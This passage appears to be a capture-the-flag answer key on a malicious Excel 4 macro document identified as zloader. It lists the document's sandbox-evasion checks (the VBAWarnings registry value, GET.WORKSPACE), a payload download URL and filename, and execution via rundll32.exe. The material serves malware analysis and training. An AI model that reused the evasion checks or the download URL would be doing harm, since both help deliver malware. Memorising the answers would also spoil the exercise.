6. Sample2: This document uses reg.exe. What registry key is it checking ? VBAWarnings
7. Sample2: From the use of reg.exe, what value of the assessed key indicates a sandbox environment ? 0x1
8. Sample2: This document performs several additional anti-analysis checks. What Excel 4 macro function does it use ? GET.WORKSPACE
9. Sample2: This document checks for the name of the environment in which Excel is running. What value is it using to compare ? Windows
10. Sample2: What type of payload is downloaded ? dll
11. Sample2: What URL does the malware download the payload from ? https://ethelenecrace.xyz/fbb3
12. Sample2: What is the filename that the payload is saved as ? bmjn5ef.html
13. Sample2: How is the payload executed? For example, mshta.exe rundll32.exe
14. Sample2: What was the malware family ? zloader